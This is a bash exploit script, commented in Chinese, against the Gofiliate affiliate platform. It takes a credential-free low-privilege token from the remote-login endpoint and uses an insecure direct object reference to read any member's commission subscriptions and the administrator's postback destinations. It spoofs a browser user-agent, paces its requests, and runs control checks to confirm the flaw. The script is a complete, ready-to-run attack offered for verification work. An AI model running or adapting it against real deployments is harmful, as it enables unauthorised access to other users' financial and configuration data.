#!/usr/bin/env bash
# Gofiliate 联盟后台 /affiliate/account/subscription-list/{user_id} 与
#                     /affiliate/account/postbacks/{user_id}
#   —— 只校验 Authorization 令牌有效，不校验 path user_id 与令牌身份一致
#      ⇒ role_id=0 低权会话可读任意会员（含管理员）的佣金订阅与 postback 回传配置
# 用法: bash gofiliate_subscription_postbacks_idor.sh http://<IP>:8081
# 前置: 源站可达（X-Powered-By: Gofiliate）；低权 token 由
#       GET /affiliate/account/remote-login/{任意串} 从 403 响应体第二段取得
# 铁律: 全程 curl -sk --noproxy '*' 直连；token 裸值放 Authorization（不加 Bearer）；串行 >=3s
set -u

H="${1:-http://127.0.0.1:8081}"; H="${H%/}"
UA="${ARTEX_UA:-Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36}"
C=(curl -sk --noproxy '*' -A "$UA" -m 20)
OUT="./gofiliate_sub_idor_$(date +%s)"; mkdir -p "$OUT"

pick() { # pick <FILE> <REGEX>
  python3 - "$1" "$2" <<'PY'
import re,sys
b=open(sys.argv[1],encoding='utf-8',errors='replace').read()
m=re.search(sys.argv[2],b)
print(m.group(1) if m else '')
PY
}

echo "=== 0) 指纹（无 X-Powered-By: Gofiliate 就换路径族/换目标） ==="
"${C[@]}" -D "$OUT/root.hdr" -o /dev/null -w 'GET / -> %{http_code} %{size_download}B\n' "$H/"
grep -i '^x-powered-by' "$OUT/root.hdr" || echo "  [!] 未见 X-Powered-By，可能落在前置层或不是本平台"

echo
echo "=== 1) 取低权会话（零凭据；响应体 403 + 200 双写） ==="
PROBE="probe_$(date +%s)_$RANDOM"
"${C[@]}" -o "$OUT/mint.body" -w "GET /affiliate/account/remote-login/$PROBE -> %{http_code} %{size_download}B\n" \
  "$H/affiliate/account/remote-login/$PROBE"
TOK=$(pick "$OUT/mint.body" '"access_token"\s*:\s*"([^"]+)"')
SELF=$(pick "$OUT/mint.body" '"user_id"\s*:\s*(\d+)')
ROLE=$(pick "$OUT/mint.body" '"role_id"\s*:\s*(\d+)')
[ -n "$TOK" ] || { echo "  [x] 未取到 access_token：目标不适用本条 / 已修复"; exit 1; }
echo "  access_token = ${TOK:0:8}...<REDACTED>"
echo "  user_id      = ${SELF}   role_id = ${ROLE}   (role_id=0 = 最低权; 身份由后端固定，不可指定)"
printf '%s' "$TOK" > "$OUT/token.txt"; chmod 600 "$OUT/token.txt"

A=(-H "Authorization: $TOK")

echo
echo "=== 2) 基线：读自己（证明路由在、参数位正确） ==="
"${C[@]}" "${A[@]}" -o "$OUT/sub_self.json" \
  -w "GET /affiliate/account/subscription-list/$SELF -> %{http_code} %{size_download}B\n" \
  "$H/affiliate/account/subscription-list/$SELF"
head -c 300 "$OUT/sub_self.json"; echo

echo
echo "=== 3) 主判据：只换 path user_id，仍用同一枚令牌（跨用户读佣金订阅） ==="
for i in 1 100 101 102 103 104 999999; do
  "${C[@]}" "${A[@]}" -o "$OUT/sub_$i.json" \
    -w "  /subscription-list/$i -> %{http_code} %{size_download}B  " \
    "$H/affiliate/account/subscription-list/$i"
  head -c 150 "$OUT/sub_$i.json"; echo
  sleep 3
done
echo "  期望: 1/100/101/103/104 均 200 且 body 的 user_id 等于请求的 id、内容互不相同"
echo "        999999 -> 200 / 4B \"null\"（无存在性过滤、也不是兜底页）"

echo
echo "=== 4) 第二读点：postbacks/{user_id}（管理员回传目标） ==="
for i in 1 "$SELF" 100 101 102; do
  "${C[@]}" "${A[@]}" -o "$OUT/pb_$i.json" \
    -w "  /postbacks/$i -> %{http_code} %{size_download}B  " \
    "$H/affiliate/account/postbacks/$i"
  head -c 200 "$OUT/pb_$i.json"; echo
  sleep 3
done
echo "  期望: /1 = 200 且含 destination 与 {clickid}/{amount} 模板；本人与普通会员 = 200 / \"[]\""

echo
echo "=== 5) 决定性阴阳对照（同一令牌；证明是单 handler 漏挂，不是整站无鉴权） ==="
for p in account/commission-list/1 account/campaign-list/1 media/campaigns/1; do
  "${C[@]}" "${A[@]}" -o "$OUT/neg403.json" \
    -w "  /affiliate/$p -> %{http_code} %{size_download}B  " "$H/affiliate/$p"
  head -c 160 "$OUT/neg403.json"; echo
  sleep 3
done
echo "  期望: 403 + \"Supplied user doesn't match the API Key\" / \"[GET] Forbidden\""

echo
echo "=== 6) 无令牌基线（证明令牌校验确实存在） ==="
"${C[@]}" -o "$OUT/anon.json" \
  -w "  /subscription-list/1 (no Authorization) -> %{http_code} %{size_download}B  " \
  "$H/affiliate/account/subscription-list/1"
head -c 120 "$OUT/anon.json"; echo
echo "  期望: 401 / 65B {\"code\":401,\"message\":\"Account access token is no longer valid.\"}"

echo
echo "=== 结论 ==="
echo "  ① 同 token: /subscription-list/{1,100,101,...} 与 /postbacks/1 均 200 且回他人真实数据"
echo "  ② 同 token: /commission-list/1、/campaign-list/1、/media/campaigns/1 均 403 ⇒ 定位到具体 handler"
echo "  ③ 无 token : 401/65B                              ⇒ 鉴权在、归属校验缺"
echo "  ④ 边界: 纯读。settings/payment-details/1（exit 52）与 reports/breakdown（500 strconv.Atoi）未证实越权，勿写入结论"
echo "  产物: $OUT (token.txt 已写盘，复用后请清理)"